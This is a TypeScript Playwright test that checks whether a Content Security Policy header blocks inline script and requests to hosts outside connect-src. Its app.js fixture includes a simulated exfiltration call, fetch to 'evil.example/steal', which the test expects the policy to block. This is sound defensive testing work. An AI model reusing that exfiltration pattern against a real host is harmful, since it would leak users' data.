/**
 * Example 3: prove in a real browser that our CSP header blocks injected inline script
 * and calls to hosts not in connect-src, while our own same-origin script still runs.
 *
 * Uses the pre-installed Playwright Chromium and a tiny local server that sends the
 * policy as an HTTP header (OWASP: prefer the header over a meta tag).
 *
 * Run: node knowledge/security-engineer/examples/03-csp-blocks-inline-script.ts
 */
import assert from "node:assert/strict";
import http from "node:http";
import { createRequire } from "node:module";
import type { AddressInfo } from "node:net";

const require = createRequire(import.meta.url);
const { chromium } = require("playwright");

const CSP = [
  "default-src 'self'", "script-src 'self'", "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:", "connect-src 'self' https://api.adviceslip.com https://uselessfacts.jsph.pl",
  "frame-ancestors 'none'", "base-uri 'self'", "form-action 'self'",
].join("; ");

const html = `<!doctype html><html lang="en"><body>
<p id="out">waiting</p>
<script>window.inlineRan = true;</script>
<script src="/app.js"></script>
</body></html>`;
const appJs = `
window.appRan = true;
window.violations = [];
document.addEventListener("securitypolicyviolation", (e) => window.violations.push(e.violatedDirective));
document.getElementById("out").textContent = "app loaded";
fetch("https://evil.example/steal").then(() => (window.exfil = "sent"), () => (window.exfil = "blocked"));
`;

const server = http.createServer((req, res) => {
  if (req.url === "/app.js") { res.writeHead(200, { "content-type": "text/javascript", "content-security-policy": CSP }); return res.end(appJs); }
  res.writeHead(200, { "content-type": "text/html", "content-security-policy": CSP });
  res.end(html);
});
await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}/`;

const browser = await chromium.launch();
try {
  const page = await browser.newPage();
  const consoleErrors: string[] = [];
  page.on("console", (m: { type(): string; text(): string }) => { if (m.type() === "error") consoleErrors.push(m.text()); });
  await page.goto(url);
  await page.waitForFunction(() => (window as unknown as { exfil?: string }).exfil !== undefined);
  const state = await page.evaluate(() => {
    const w = window as unknown as { inlineRan?: boolean; appRan?: boolean; exfil?: string; violations: string[] };
    return { inlineRan: w.inlineRan ?? false, appRan: w.appRan ?? false, exfil: w.exfil, violations: w.violations, text: document.getElementById("out")!.textContent };
  });
  assert.equal(state.inlineRan, false, "inline script must be blocked");
  assert.equal(state.appRan, true, "same-origin script must run");
  assert.equal(state.text, "app loaded");
  assert.equal(state.exfil, "blocked", "fetch to a host outside connect-src must fail");
  assert.ok(state.violations.includes("connect-src"), "the browser reported the connect-src violation");
  assert.ok(consoleErrors.some((e) => /Content Security Policy/i.test(e)), "the inline block was reported in the console");
  console.log("03-csp-blocks-inline-script: all checks passed");
} finally {
  await browser.close();
  server.close();
}
